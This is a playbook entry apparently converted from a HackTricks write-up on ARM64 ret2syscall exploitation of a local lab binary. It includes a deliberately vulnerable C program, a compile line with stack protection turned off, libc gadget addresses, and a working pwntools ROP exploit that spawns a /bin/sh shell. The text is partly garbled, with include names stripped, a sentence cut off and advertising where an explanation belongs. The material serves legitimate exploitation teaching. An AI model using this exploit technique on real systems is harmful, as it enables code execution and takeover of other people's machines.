---
id: challenge-ret2syscall-arm64-ef9e97
name: Ret2syscall - ARM64
description: We are going to use the example from the page: {% content-ref url="../../stack-overflow/ret2win/ret2win-arm64.md" %} ret2win-arm64.md {% endcontent-ref %} Compile without pie and canary:
category: pwn
triggers: [ret2syscall - arm64, ret2libc, unknown, ret2syscall, arm64]
tools: [python, pwntools, file]
artifacts: [.so]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-7ae603c25c47
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Ret2syscall - ARM64

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-7ae603c25c47.json` (`TECH-13BEDE669CAB7129`)
**Source validation:** `imported`

## When to use

- Ret2syscall - ARM64
- ret2libc
- Unknown

## Steps

### 1. Code

We are going to use the example from the page: {% content-ref url="../../stack-overflow/ret2win/ret2win-arm64.md" %} ret2win-arm64.md {% endcontent-ref %} Compile without pie and canary:

```bash
#include 
#include 

void win() {
    printf("Congratulations!\n");
}

void vulnerable_function() {
    char buffer[64];
    read(STDIN_FILENO, buffer, 256); // <-- bof vulnerability
}

int main() {
    vulnerable_function();
    return 0;
}
```

### 2. Code (command 2)

We are going to use the example from the page: {% content-ref url="../../stack-overflow/ret2win/ret2win-arm64.md" %} ret2win-arm64.md {% endcontent-ref %} Compile without pie and canary:

```bash
clang -o ret2win ret2win.c -fno-stack-protector
```

### 3. Gadgets

In order to prepare the call for the syscall it's needed the following configuration: x8: 221 Specify sys_execve x0: ptr to "/bin/sh" specify file to execute x1: 0 specify no arguments passed x2: 0 specify no environment variables passed Using ROPgadget.py I was able to locate the following gadgets in the libc library of the machine: {% code overflow="wrap" %} With the previous gadgets we can control all the needed registers from the stack and use x5 to jump to the second gadget to call the sysc Documented artifact: ;Load x0, x1 and x3 from stack and x5 and call x5 0x0000000000114c30: ldp x3, x0, [sp, #8] ; ldp x1, x4, [sp, #0x18] ; ldr x5, [sp, #0x58] ; ldr x2, [sp, #0xe0] ; blr x5 ;Move execve syscall (0xdd) to x8 and call it 0x00000000000bb97c : nop ; nop ; mov x8, #0xdd ; svc #0

### 4. Exploit

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @hacktricks\_live. Share your hacking tricks by submitting PRs to the HackTricks and HackTric

```python
from pwn import *

p = process('./ret2syscall')
elf = context.binary = ELF('./ret2syscall')
libc = ELF("/usr/lib/aarch64-linux-gnu/libc.so.6")
libc.address = 0x0000fffff7df0000 # ASLR disabled
binsh = next(libc.search(b"/bin/sh")) 

stack_offset = 72

#0x0000000000114c2c : bl #0x133070 ; ldp x3, x0, [sp, #8] ; ldp x1, x4, [sp, #0x18] ; ldr x5, [sp, #0x58] ; ldr x2, [sp, #0xe0] ; blr x5
load_x0_x1_x2 = libc.address + 0x114c30 # ldp x3, x0, [sp, #8] ; ldp x1, x4, [sp, #0x18] ; ldr x5, [sp, #0x58] ; ldr x2, [sp, #0xe0] ; blr x5

# 0x00000000000bb97c : nop ; nop ; mov x8, #0xdd ; svc #0
call_execve = libc.address + 0xbb97c

print("/bin/sh in: " + hex(binsh))
print("load_x0_x1_x2 in: " + hex(load_x0_x1_x2))
print("call_execve in: " + hex(call_execve))

# stack offset
bof = b"A" * (stack_offset)
bof += p64(load_x0_x1_x2)

# ldp x3, x0, [sp, #8]
rop = b"BBBBBBBBBBBBBBBB" #x3
rop += p64(binsh) #x0

# ldp x1, x4, [sp, #0x18]
rop += b"C"*(0x18 - len(rop))
rop += p64(0x00) # x1
rop += b"CCCCCCCC" #x4

# ldr x5, [sp, #0x58]
rop += b"D"*(0x58 - len(rop))
rop += p64(call_execve) # x5

# ldr x2, [sp, #0xe0]
rop += b"E" * (0xe0 - len(rop))
rop += p64(0x00) # x2

payload = bof + rop

p.sendline(payload)

p.interactive()
```

## Placeholders to review

`STDIN_FILENO`, `ASLR`, `BBBBBBBBBBBBBBBB`, `CCCCCCCC`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
